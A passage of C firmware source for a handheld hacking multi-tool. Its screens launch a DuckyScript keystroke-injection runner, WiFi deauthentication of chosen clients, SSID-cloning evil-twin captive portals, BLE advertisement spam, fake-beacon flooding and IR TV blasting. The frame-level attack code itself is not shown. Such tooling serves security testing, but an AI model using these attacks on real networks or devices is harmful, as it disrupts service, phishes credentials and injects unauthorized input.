  cmd[ci] = 0;
  char* arg = q; while (*arg == ' ' || *arg == '\t') arg++;

  if (!strcasecmp(cmd, "REM")) return;
  if (!strcasecmp(cmd, "STRING"))   { duck_type_string(arg); return; }
  if (!strcasecmp(cmd, "STRINGLN")) { duck_type_string(arg); duck_press(0, 0x28); return; }
  if (!strcasecmp(cmd, "DELAY"))    { int ms = atoi(arg); if (ms > 0) vTaskDelay(pdMS_TO_TICKS(ms)); return; }
  if (!strcasecmp(cmd, "DEFAULT_DELAY") || !strcasecmp(cmd, "DEFAULTDELAY")) { g_duck_defdelay = atoi(arg); return; }

  // Otherwise a key / modifier combo: tokenize the whole line.
  uint8_t mod = 0, usage = 0; bool anyKey = false, shift = false;
  char* tk = strtok(line, " \t");
  while (tk) {
    uint8_t mbit;
    if (is_mod_token(tk, &mbit)) mod |= mbit;
    else { uint8_t u; bool s2; if (key_token_usage(tk, &u, &s2)) { usage = u; if (s2) shift = true; anyKey = true; } }
    tk = strtok(NULL, " \t");
  }
  if (shift) mod |= 0x02;
  if (mod || anyKey) duck_press(mod, usage);
}

static void duck_run(const char* name) {
  char path[SD_NAME_MAX + 8];
  snprintf(path, sizeof(path), "/duck/%s", name);
  char* buf = (char*)malloc(DUCK_SCRIPT_MAX);
  if (!buf) { show_msg("DUCK", "Out of memory."); return; }
  int n = sd_read_file(path, buf, DUCK_SCRIPT_MAX);
  if (n < 0) { free(buf); show_msg("DUCK", "Read failed."); return; }
  g_duck_defdelay = 0;
  char* line = buf;
  while (line && *line) {
    char* nl = strchr(line, '\n');
    if (nl) *nl = 0;
    size_t ll = strlen(line);
    if (ll && line[ll - 1] == '\r') line[ll - 1] = 0;
    duck_exec_line(line);
    if (g_duck_defdelay > 0) vTaskDelay(pdMS_TO_TICKS(g_duck_defdelay));
    if (duck_check_abort()) break;
    line = nl ? nl + 1 : 0;
  }
  free(buf);
}

static bool ends_txt(const char* n) {
  size_t l = strlen(n);
  return l > 4 && !strcasecmp(n + l - 4, ".txt");
}
static void duck_reload() {
  g_duck_count = 0; g_duck_sel = 0; g_duck_top = 0;
  if (!g_duck_ok || !g_duck) return;
  bool t; int n = sd_list("/duck", g_duck, DUCK_MAX, &t);
  int w = 0;
  for (int i = 0; i < n; i++)
    if (!g_duck[i].is_dir && ends_txt(g_duck[i].name)) { if (w != i) g_duck[w] = g_duck[i]; w++; }
  g_duck_count = w;
}

static void duck_open(Xport xp) {
  g_xport = xp;
  if (xp == XPORT_USB) uhid_start("Nexus"); else bhid_start("Nexus");
  g_duck_ok = sd_mount();
  if (g_duck_ok) {
    sd_make_dir("/duck");    // harmless if it exists
    if (!g_duck) { g_duck = (sd_entry_t*)malloc(sizeof(sd_entry_t) * DUCK_MAX); if (!g_duck) g_duck_ok = false; }
  }
  duck_reload();
  g_view = VIEW_DUCK;
}
static void duck_close() {
  if (g_xport == XPORT_USB) uhid_stop(); else bhid_stop();
  if (g_duck) { free(g_duck); g_duck = 0; }
  sd_unmount();
  g_duck_ok = false; g_duck_count = 0;
  leave_screen();
}

static void draw_duck() {
  canvas.fillSprite(C_BG);
  char ttl[16]; snprintf(ttl, sizeof(ttl), "DUCK %s", xport_name());
  draw_statusbar(ttl);
  canvas.setFont(&fonts::Font2);
  if (g_duck_count == 0) {
    canvas.setTextColor(C_DIM, C_BG);
    canvas.setTextDatum(textdatum_t::top_left);
    canvas.drawString("no scripts in /duck", 12, LIST_Y + 4);
    canvas.drawString("add .txt payloads", 12, LIST_Y + 26);
  }
  for (int i = 0; i < VIS; i++) {
    int idx = g_duck_top + i;
    if (idx >= g_duck_count) break;
    int y = LIST_Y + i * ROW_H;
    bool sel = (idx == g_duck_sel);
    if (sel) canvas.fillRoundRect(4, y, W - 8, ROW_H - 2, 3, C_SELBG);
    canvas.setTextDatum(textdatum_t::top_left);
    canvas.setTextColor(C_TEXT, sel ? C_SELBG : C_BG);
    canvas.drawString(g_duck[idx].name, 12, y + 3);
  }
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString(", back", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}
static void tick_duck() {
  char k = kb_poll();
  if (!k) return;
  switch (k) {
    case ';': if (g_duck_sel > 0) g_duck_sel--; if (g_duck_sel < g_duck_top) g_duck_top = g_duck_sel; break;
    case '.': if (g_duck_sel < g_duck_count - 1) g_duck_sel++; if (g_duck_sel >= g_duck_top + VIS) g_duck_top = g_duck_sel - VIS + 1; break;
    case '/': case '\n': case '\r':
      if (g_duck_count > 0) { g_duckrun_idx = g_duck_sel; g_duckrun_state = 0; g_view = VIEW_DUCKRUN; }
      break;
    case ',': case '`': duck_close(); break;
    default: break;
  }
}

static void draw_duckrun() {
  canvas.fillSprite(C_BG);
  draw_statusbar(g_duck[g_duckrun_idx].name);
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  bool conn = hid_connected();
  if (g_duckrun_state == 1)      { canvas.setTextColor(C_AMBER, C_BG);  canvas.drawString("RUNNING...", 12, LIST_Y + 4); }
  else if (g_duckrun_state == 2) { canvas.setTextColor(C_ACCENT, C_BG); canvas.drawString("done", 12, LIST_Y + 4); }
  else if (conn)                 { canvas.setTextColor(C_ACCENT, C_BG); canvas.drawString("host connected", 12, LIST_Y + 4); }
  else if (g_xport == XPORT_USB) { canvas.setTextColor(C_AMBER, C_BG);  canvas.drawString("waiting for USB host", 12, LIST_Y + 4); }
  else                           { canvas.setTextColor(C_AMBER, C_BG);  canvas.drawString("advertising  PIN " NEXUS_PIN, 12, LIST_Y + 4); }
  canvas.setTextColor(C_TEXT, C_BG);
  canvas.drawString(conn ? "Enter: run payload" : "connect host first", 12, LIST_Y + 28);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("` abort during run   , back", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}
static void tick_duckrun() {
  char k = kb_poll();
  if (!k) return;
  if (k == '/' || k == '\n' || k == '\r') {
    if (!hid_connected()) return;
    g_duckrun_state = 1;
    draw_duckrun();                 // show RUNNING before the blocking run
    duck_run(g_duck[g_duckrun_idx].name);
    g_duckrun_state = 2;
  } else if (k == ',' || k == '`') {
    g_view = VIEW_DUCK;
  }
}

// ---------- WiFi screens ----------
static int rssi_bars(int r) {
  if (r >= -55) return 4;
  if (r >= -65) return 3;
  if (r >= -75) return 2;
  if (r >= -85) return 1;
  return 0;
}

static void wifi_scan_now() {
  if (!g_aps) return;
  canvas.fillSprite(C_BG);
  draw_statusbar("WiFi Scan");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::middle_center);
  canvas.setTextColor(C_ACCENT, C_BG);
  canvas.drawString("Scanning...", W / 2, H / 2);
  canvas.pushSprite(LMARGIN, 0);
  g_ap_count = wifi_net_scan(g_aps, WIFI_MAX_AP);
  g_ap_sel = 0; g_ap_top = 0;
}

static void draw_wifiscan() {
  canvas.fillSprite(C_BG);
  char title[24];
  snprintf(title, sizeof(title), "WiFi (%d)", g_ap_count);
  draw_statusbar(title);
  canvas.setFont(&fonts::Font2);
  if (g_ap_count == 0) {
    canvas.setTextDatum(textdatum_t::middle_center);
    canvas.setTextColor(C_DIM, C_BG);
    canvas.drawString("no networks - r to scan", W / 2, H / 2);
    canvas.pushSprite(LMARGIN, 0);
    return;
  }
  for (int i = 0; i < VIS && g_ap_top + i < g_ap_count; i++) {
    int idx = g_ap_top + i;
    int y = LIST_Y + i * ROW_H;
    bool sel = (idx == g_ap_sel);
    if (sel) canvas.fillRoundRect(4, y, W - 8, ROW_H - 2, 3, C_SELBG);
    wifi_ap_t* a = &g_aps[idx];
    bool open = (a->authmode == 0);
    canvas.setTextDatum(textdatum_t::top_left);
    canvas.setTextColor(open ? C_TEXT : C_AMBER, sel ? C_SELBG : C_BG);
    canvas.drawString(a->ssid, 14, y + 3);
    int bx = W - 44, by = y + 4;
    int bars = rssi_bars(a->rssi);
    for (int b = 0; b < 4; b++) {
      int bh = 4 + b * 3;
      uint16_t col = (b < bars) ? C_ACCENT : C_DIM;
      canvas.fillRect(bx + b * 5, by + (13 - bh), 3, bh, col);
    }
  }
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("ret join  i info  r scan", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void tick_wifiscan() {
  char k = kb_poll();
  if (!k) return;
  switch (k) {
    case ';':
      if (g_ap_sel > 0) { g_ap_sel--; if (g_ap_sel < g_ap_top) g_ap_top = g_ap_sel; }
      break;
    case '.':
      if (g_ap_sel < g_ap_count - 1) {
        g_ap_sel++;
        if (g_ap_sel >= g_ap_top + VIS) g_ap_top = g_ap_sel - VIS + 1;
      }
      break;
    case 'r': case 'R':
      wifi_scan_now();
      break;
    case 'i': case 'I': {
      if (g_ap_count == 0) break;
      wifi_ap_t* a = &g_aps[g_ap_sel];
      snprintf(g_wifi_stat, sizeof(g_wifi_stat),
        "%s\nbssid %02X:%02X:%02X:%02X:%02X:%02X\nch %d  %s  %d dBm",
        a->ssid, a->bssid[0], a->bssid[1], a->bssid[2],
        a->bssid[3], a->bssid[4], a->bssid[5],
        a->channel, wifi_net_auth_str(a->authmode), a->rssi);
      show_msg("NETWORK", g_wifi_stat);
      break;
    }
    case '/': case '\n': case '\r': {
      if (g_ap_count == 0) break;
      wifi_ap_t* a = &g_aps[g_ap_sel];
      if (g_deauth_mode) {
        // Remember the target AP, then discover its clients on its channel.
        memcpy(g_deauth_bssid, a->bssid, 6);
        g_deauth_chan = a->channel;
        strncpy(g_deauth_ssid, a->ssid, sizeof(g_deauth_ssid) - 1);
        g_deauth_ssid[sizeof(g_deauth_ssid) - 1] = 0;
        g_deauth_mode = false;
        g_sta_all = true;
        g_sta_cur = 0; g_sta_top = 0;
        memset(g_sta_sel, 0, sizeof(g_sta_sel));
        stationscan_start(g_deauth_bssid, g_deauth_chan);
        g_view = VIEW_STAPICK;
        break;
      }
      if (g_evil_mode) {
        // Clone the picked SSID into the open AP name, then pick the page.
        strncpy(g_cap_name, a->ssid, sizeof(g_cap_name) - 1);
        g_cap_name[sizeof(g_cap_name) - 1] = 0;
        g_evil_mode = false;
        cap_open_picker();
        break;
      }
      strncpy(g_wifi_ssel, a->ssid, sizeof(g_wifi_ssel) - 1);
      g_wifi_ssel[sizeof(g_wifi_ssel) - 1] = 0;
      g_wifi_auth = a->authmode;
      if (a->authmode == 0) { g_wifi_pass[0] = 0; g_wifi_from_saved = false; do_wifi_connect(g_wifi_ssel, g_wifi_pass); }
      else if (wifi_cred_get(g_wifi_ssel, g_wifi_pass, sizeof(g_wifi_pass))) { g_wifi_from_saved = true; do_wifi_connect(g_wifi_ssel, g_wifi_pass); }
      else begin_text(TIN_WIFIPASS, "");
      break;
    }
    case ',': case '`':
      g_evil_mode = false;
      g_deauth_mode = false;
      leave_screen();
      break;
    default: break;
  }
}

static void draw_wifistat() {
  canvas.fillSprite(C_BG);
  draw_statusbar("WiFi Status");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  if (!g_wifi_connected) {
    canvas.setTextColor(C_RED, C_BG);
    canvas.drawString("Connect failed", 10, y);
    canvas.setTextColor(C_TEXT, C_BG);
    canvas.drawString(g_wifi_ssel, 10, y + 20);
    canvas.setTextColor(C_DIM, C_BG);
    canvas.drawString("wrong password?", 10, y + 42);
    canvas.setTextDatum(textdatum_t::bottom_left);
    canvas.drawString(", back", 8, H - 2);
    canvas.pushSprite(LMARGIN, 0);
    return;
  }
  char ip[16] = {0}, gw[16] = {0};
  wifi_net_sta_ipinfo(ip, gw, 16);
  int rssi = wifi_net_rssi();
  char l[40];
  canvas.setTextColor(C_TEXT, C_BG);
  canvas.drawString(g_wifi_ssel, 10, y);
  canvas.setTextColor(C_DIM, C_BG);
  snprintf(l, sizeof(l), "ip  %s", ip); canvas.drawString(l, 10, y + 18);
  snprintf(l, sizeof(l), "gw  %s", gw); canvas.drawString(l, 10, y + 34);
  canvas.setTextColor(C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "rssi %d dBm", rssi); canvas.drawString(l, 10, y + 52);
  int bars = rssi_bars(rssi);
  for (int b = 0; b < 4; b++) {
    int bh = 4 + b * 3;
    uint16_t col = (b < bars) ? C_ACCENT : C_DIM;
    canvas.fillRect(150 + b * 6, y + 52 + (13 - bh), 4, bh, col);
  }
  const char* v = (g_wifi_inet == 1) ? "Internet: YES"
                : (g_wifi_inet == 0) ? "Internet: NO" : "Internet: ?";
  canvas.setTextColor((g_wifi_inet == 1) ? C_ACCENT
                    : (g_wifi_inet == 0) ? C_RED : C_DIM, C_BG);
  canvas.drawString(v, 10, y + 70);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("r test  t time  d disc  , back", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void tick_wifistat() {
  char k = kb_poll();
  if (!k) return;
  switch (k) {
    case 'r': case 'R': {
      canvas.fillSprite(C_BG);
      draw_statusbar("WiFi");
      canvas.setFont(&fonts::Font2);
      canvas.setTextDatum(textdatum_t::middle_center);
      canvas.setTextColor(C_ACCENT, C_BG);
      canvas.drawString("Checking internet...", W / 2, H / 2);
      canvas.pushSprite(LMARGIN, 0);
      g_wifi_inet = g_wifi_connected ? wifi_net_check_internet() : -1;
      break;
    }
    case 't': case 'T': {
      if (!g_wifi_connected) break;
      canvas.fillSprite(C_BG);
      draw_statusbar("WiFi");
      canvas.setFont(&fonts::Font2);
      canvas.setTextDatum(textdatum_t::middle_center);
      canvas.setTextColor(C_ACCENT, C_BG);
      canvas.drawString("Syncing time...", W / 2, H / 2);
      canvas.pushSprite(LMARGIN, 0);
      if (wifi_net_sntp_sync(g_wifi_stat, sizeof(g_wifi_stat)))
        show_msg("NTP TIME", g_wifi_stat);
      else
        show_msg("NTP TIME", "Sync failed.\nNo internet or\nNTP blocked.");
      break;
    }
    case 'd': case 'D':
      wifi_net_disconnect();
      g_wifi_connected = false;
      g_view = VIEW_WIFISCAN;
      wifi_scan_now();
      break;
    case ',': case '`':
      g_view = VIEW_WIFISCAN;
      break;
    default: break;
  }
}

static void draw_hotspot() {
  canvas.fillSprite(C_BG);
  draw_statusbar("Hotspot ON");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char ip[16] = {0};
  wifi_net_ap_ipinfo(ip, 16);
  int cl = wifi_net_ap_clients();
  bool open = (strlen(g_ap_pass) < 8);
  char l[80];
  canvas.setTextColor(C_TEXT, C_BG);
  snprintf(l, sizeof(l), "ssid %s", g_ap_ssid); canvas.drawString(l, 10, y);
  canvas.setTextColor(C_DIM, C_BG);
  snprintf(l, sizeof(l), "pass %s", open ? "(open)" : g_ap_pass); canvas.drawString(l, 10, y + 18);
  snprintf(l, sizeof(l), "ip   %s", ip); canvas.drawString(l, 10, y + 34);
  canvas.setTextColor(C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "clients  %d", cl); canvas.drawString(l, 10, y + 54);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("d stop   , back", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void tick_hotspot() {
  char k = kb_poll();
  if (!k) return;
  if (k == 'd' || k == 'D' || k == ',' || k == '`') {
    wifi_net_ap_stop();
    g_view = VIEW_MENU;
    g_last = k;
  }
}

static void draw_sniff() {
  canvas.fillSprite(C_BG);
  draw_statusbar("Sniffer ON");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char ip[20] = {0}; usb_net_ip(ip, sizeof(ip));
  char l[80];
  canvas.setTextColor(C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "ch %u   frames %u",
           (unsigned)sniffer_channel(), (unsigned)sniffer_frames());
  canvas.drawString(l, 10, y);
  snprintf(l, sizeof(l), "devices  %u", (unsigned)sniffer_devices());
  canvas.drawString(l, 10, y + 18);
  canvas.setTextColor(C_TEXT, C_BG);
  canvas.drawString("open on the PC:", 10, y + 42);
  canvas.setTextColor(C_DIM, C_BG);
  snprintf(l, sizeof(l), "http://%s/sniff/", ip);
  canvas.drawString(l, 10, y + 58);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString(", back (NCM stays up)", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}
static void tick_sniff() {
  char k = kb_poll();
  if (k == ',' || k == '`') { g_view = VIEW_MENU; g_last = k; }
}

// Station picker: choose ALL (broadcast) or check specific discovered clients.
// The scanner parks on the AP channel and fills the list live.
static void draw_stapick() {
  canvas.fillSprite(C_BG);
  int n = stationscan_count();
  char title[28];
  snprintf(title, sizeof(title), "Clients (%d)", n);
  draw_statusbar(title);
  canvas.setFont(&fonts::Font2);
  int total = n + 1;                        // row 0 = ALL
  if (g_sta_cur >= total) g_sta_cur = total - 1;
  if (g_sta_cur < 0) g_sta_cur = 0;
  if (g_sta_cur < g_sta_top) g_sta_top = g_sta_cur;
  if (g_sta_cur >= g_sta_top + VIS) g_sta_top = g_sta_cur - VIS + 1;
  char l[48];
  for (int r = 0; r < VIS && g_sta_top + r < total; r++) {
    int idx = g_sta_top + r;
    int y = LIST_Y + r * ROW_H;
    bool sel = (idx == g_sta_cur);
    if (sel) canvas.fillRoundRect(4, y, W - 8, ROW_H - 2, 3, C_SELBG);
    uint16_t bg = sel ? C_SELBG : C_BG;
    canvas.setTextDatum(textdatum_t::top_left);
    if (idx == 0) {
      canvas.setTextColor(C_AMBER, bg);
      snprintf(l, sizeof(l), "[%c] ALL (broadcast)", g_sta_all ? 'x' : ' ');
      canvas.drawString(l, 10, y + 3);
    } else {
      int si = idx - 1;
      uint8_t mac[6]; int8_t rssi = 0; uint32_t pk = 0;
      if (!stationscan_get(si, mac, &rssi, &pk)) continue;
      canvas.setTextColor(C_TEXT, bg);
      char vn[20]; mac_label(mac, vn, sizeof(vn));
      snprintf(l, sizeof(l), "[%c] %s %02X:%02X",
               (si < STA_SEL_MAX && g_sta_sel[si]) ? 'x' : ' ',
               vn, mac[4], mac[5]);
      canvas.drawString(l, 10, y + 3);
      canvas.setTextColor(C_DIM, bg);
      snprintf(l, sizeof(l), "%ddBm %u", (int)rssi, (unsigned)pk);
      canvas.setTextDatum(textdatum_t::top_right);
      canvas.drawString(l, W - 10, y + 3);
    }
  }
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("ret pick  d start  , back", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}
static void tick_stapick() {
  char k = kb_poll();
  if (!k) return;
  int n = stationscan_count();
  int total = n + 1;
  switch (k) {
    case ';': if (g_sta_cur > 0) { g_sta_cur--; g_ui_dirty = true; } break;
    case '.': if (g_sta_cur < total - 1) { g_sta_cur++; g_ui_dirty = true; } break;
    case '/': case '\n': case '\r': case ' ':
      if (g_sta_cur == 0) g_sta_all = !g_sta_all;
      else {
        int si = g_sta_cur - 1;
        if (si < STA_SEL_MAX) { g_sta_sel[si] = !g_sta_sel[si]; g_sta_all = false; }
      }
      g_ui_dirty = true;
      break;
    case 'd': case 'D': {
      static uint8_t tgts[STA_SEL_MAX][6];
      int cnt = 0;
      if (!g_sta_all) {
        for (int si = 0; si < n && si < STA_SEL_MAX; si++) {
          if (!g_sta_sel[si]) continue;
          uint8_t mac[6];
          if (stationscan_get(si, mac, 0, 0)) { memcpy(tgts[cnt], mac, 6); cnt++; }
        }
      }
      stationscan_stop();
      deauther_start_targets(g_deauth_bssid, g_deauth_chan, cnt ? tgts : 0, cnt);
      g_view = VIEW_DEAUTH;
      break;
    }
    case 'r': case 'R':
      stationscan_start(g_deauth_bssid, g_deauth_chan);  // clear + restart
      memset(g_sta_sel, 0, sizeof(g_sta_sel));
      g_sta_cur = 0; g_sta_top = 0;
      g_ui_dirty = true;
      break;
    case ',': case '`':
      stationscan_stop();
      g_deauth_mode = true;        // re-arm so re-picking an AP works
      g_view = VIEW_WIFISCAN;
      g_ui_dirty = true;
      break;
    default: break;
  }
}

// Deauth: live view while deauth/disassoc bursts are transmitted at the target.
static void draw_deauth() {
  canvas.fillSprite(C_BG);
  draw_statusbar("Deauth ON");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[80];
  const uint8_t* b = deauther_bssid();
  canvas.setTextColor(C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "AP %02X:%02X:%02X:%02X:%02X:%02X",
           b[0], b[1], b[2], b[3], b[4], b[5]);
  canvas.drawString(l, 10, y);
  int nt = deauther_target_count();
  if (nt == 0) snprintf(l, sizeof(l), "ch %u   broadcast (all)", (unsigned)deauther_channel());
  else         snprintf(l, sizeof(l), "ch %u   targets %d", (unsigned)deauther_channel(), nt);
  canvas.drawString(l, 10, y + 18);
  canvas.setTextColor(C_TEXT, C_BG);
  snprintf(l, sizeof(l), "frames sent  %u", (unsigned)deauther_sent());
  canvas.drawString(l, 10, y + 42);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString(deauther_running() ? "transmitting..." : "stopped", 10, y + 60);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("d stop   , back", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}
static void tick_deauth() {
  char k = kb_poll();
  if (!k) return;
  if (k == 'd' || k == 'D') { deauther_stop(); g_ui_dirty = true; return; }
  if (k == ',' || k == '`') { deauther_stop(); g_view = VIEW_MENU; g_last = k; }
}

static void draw_blespam() {
  canvas.fillSprite(C_BG);
  draw_statusbar("BLE Spam ON");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[80];
  canvas.setTextColor(C_ACCENT, C_BG);
  canvas.drawString("Apple + MS + Google", 10, y);
  canvas.setTextColor(C_TEXT, C_BG);
  snprintf(l, sizeof(l), "adverts sent  %u", (unsigned)blespam_sent());
  canvas.drawString(l, 10, y + 24);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString(blespam_running() ? "broadcasting..." : "stopped", 10, y + 48);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("d stop   , back", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}
static void tick_blespam() {
  char k = kb_poll();
  if (!k) return;
  if (k == 'd' || k == 'D') { blespam_stop(); g_ui_dirty = true; return; }
  if (k == ',' || k == '`') { blespam_stop(); g_view = VIEW_MENU; g_last = k; }
}

static void draw_beacon() {
  canvas.fillSprite(C_BG);
  draw_statusbar("Beacon ON");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[80];
  canvas.setTextColor(C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "%d fake SSIDs", beacon_count());
  canvas.drawString(l, 10, y);
  canvas.setTextColor(C_TEXT, C_BG);
  snprintf(l, sizeof(l), "beacons sent  %u", (unsigned)beacon_sent());
  canvas.drawString(l, 10, y + 24);
  snprintf(l, sizeof(l), "channel  %u", (unsigned)beacon_channel());
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString(l, 10, y + 48);
  canvas.drawString(beacon_running() ? "transmitting..." : "stopped", 10, y + 66);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("d stop   , back", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}
static void tick_beacon() {
  char k = kb_poll();
  if (!k) return;
  if (k == 'd' || k == 'D') { beacon_stop(); g_ui_dirty = true; return; }
  if (k == ',' || k == '`') { beacon_stop(); g_view = VIEW_MENU; g_last = k; }
}

static void draw_ir() {
  canvas.fillSprite(C_BG);
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[80];
  if (g_ir_mode == 0) {
    draw_statusbar("IR Blast");
    canvas.setTextColor(C_ACCENT, C_BG);
    snprintf(l, sizeof(l), "blasting %d codes", ir_count());
    canvas.drawString(l, 10, y);
    canvas.setTextColor(C_TEXT, C_BG);
    snprintf(l, sizeof(l), "sent  %u", (unsigned)ir_blast_sent());
    canvas.drawString(l, 10, y + 24);
    int n = ir_count();
    int prog = n ? ((ir_blast_index() + 1) * 100 / n) : 0;
    snprintf(l, sizeof(l), "code %d/%d  %d%%", ir_blast_index() + 1, n, prog);
    canvas.setTextColor(C_DIM, C_BG);
    canvas.drawString(l, 10, y + 48);
    canvas.setTextColor(ir_blast_running() ? C_AMBER : C_DIM, C_BG);
    canvas.drawString(ir_blast_running() ? "point at the TV..." : "stopped", 10, y + 66);
    canvas.setTextDatum(textdatum_t::bottom_left);
    canvas.setTextColor(C_DIM, C_BG);
    canvas.drawString("d stop   , back", 8, H - 2);
  } else {
    draw_statusbar("Find My TV");
    canvas.setTextColor(C_ACCENT, C_BG);
    snprintf(l, sizeof(l), "code %d/%d  %dkHz", g_ir_find_cur + 1, ir_count(),
             ir_code_freq(g_ir_find_cur) / 1000);
    canvas.drawString(l, 10, y);
    canvas.setTextColor(C_TEXT, C_BG);
    canvas.drawString("tap / until TV reacts", 10, y + 24);
    if (g_ir_find_last >= 0) {
      snprintf(l, sizeof(l), "then ; saves #%d", g_ir_find_last);
      canvas.setTextColor(C_AMBER, C_BG);
      canvas.drawString(l, 10, y + 48);
    } else {
      canvas.setTextColor(C_DIM, C_BG);
      canvas.drawString("(nothing sent yet)", 10, y + 48);
    }
    canvas.setTextDatum(textdatum_t::bottom_left);
    canvas.setTextColor(C_DIM, C_BG);
    canvas.drawString("/ send  ; save  , back", 8, H - 2);
  }
  canvas.pushSprite(LMARGIN, 0);
}
static void tick_ir() {
  char k = kb_poll();
  if (!k) return;
  if (g_ir_mode == 0) {
    if (k == 'd' || k == 'D') { ir_blast_stop(); g_ui_dirty = true; return; }
    if (k == ',' || k == '`') { ir_blast_stop(); g_view = VIEW_MENU; g_last = k; }
    return;
  }
  if (k == '/') {
    g_ir_find_last = g_ir_find_cur;
    ir_manual_send(g_ir_find_cur);
    g_ir_find_cur = (g_ir_find_cur + 1) % ir_count();
    g_ui_dirty = true;
    return;
  }
  if (k == ';') {
    if (g_ir_find_last >= 0) {
      ir_mytv_store(g_ir_find_last);
      snprintf(g_ir_msg, sizeof(g_ir_msg), "Saved code #%d\nas My TV.", g_ir_find_last);
      ir_manual_end();
      show_msg("My TV", g_ir_msg);
      g_last = k;
    }
    return;
  }
  if (k == ',' || k == '`') { ir_manual_end(); g_view = VIEW_MENU; g_last = k; }
}

static const char* tbot_mood_name(int m) {
  static const char* N[] = {
    "neutral","happy","laugh","content","curious","surprised","excited","starstruck",
    "angry","furious","sad","crying","sleepy","love","dizzy","wink","suspicious",
    "scared","mischief","confused","lookup" };
  if (m >= 0 && m < (int)(sizeof(N)/sizeof(N[0]))) return N[m];
  return "-";
}
static const char* tbot_dir_name(int d) {
  switch (d) { case 1: return "FWD"; case 2: return "BACK";
               case 3: return "LEFT"; case 4: return "RIGHT"; default: return "stop"; }
}
static void draw_tbot_drive() {
  canvas.fillSprite(C_BG);
  draw_statusbar("TinyBot Drive");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[56];
  canvas.setTextColor(g_tbot_dir ? C_AMBER : C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "%-5s spd %d", tbot_dir_name(g_tbot_dir), g_tbot_speed);
  canvas.drawString(l, 10, y);

  tbot_telem_t t;
  if (tbot_telem_get(&t) && tbot_telem_age_ms() < 2000) {
    canvas.setTextColor(C_TEXT, C_BG);
    if (t.tof_mm < 0) snprintf(l, sizeof(l), "tof   --");
    else              snprintf(l, sizeof(l), "tof   %d.%d cm", t.tof_mm / 10, t.tof_mm % 10);
    canvas.drawString(l, 10, y + 18);
    snprintf(l, sizeof(l), "tilt  p%d r%d", t.pitch_d, t.roll_d);
    canvas.drawString(l, 10, y + 34);
    canvas.setTextColor(C_ACCENT, C_BG);
    snprintf(l, sizeof(l), "mood  %s", tbot_mood_name(t.mood));
    canvas.drawString(l, 10, y + 50);
  } else {
    canvas.setTextColor(C_DIM, C_BG);
    canvas.drawString("bot: no telemetry", 10, y + 18);
    canvas.drawString("(drive still sends)", 10, y + 34);
  }
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("wasd hkzo g=wander f=follow ;.spd t trim ,bk", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void draw_tbot_trim() {
  canvas.fillSprite(C_BG);
  draw_statusbar("TinyBot Trim");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[40];
  for (int i = 0; i < 4; i++) {
    canvas.setTextColor(i == g_tbot_wheel ? C_ACCENT : C_TEXT, C_BG);
    snprintf(l, sizeof(l), "%s%s  %d us",
             i == g_tbot_wheel ? ">" : " ", TBOT_WN[i], g_tbot_us[i]);
    canvas.drawString(l, 10, y + i * 18);
  }
  uint32_t now = pdTICKS_TO_MS(xTaskGetTickCount());
  if (now - g_tbot_saved_at < 1500) {
    canvas.setTextDatum(textdatum_t::top_right);
    canvas.setTextColor(C_AMBER, C_BG);
    canvas.drawString("SAVED", W - 8, LIST_Y);
  }
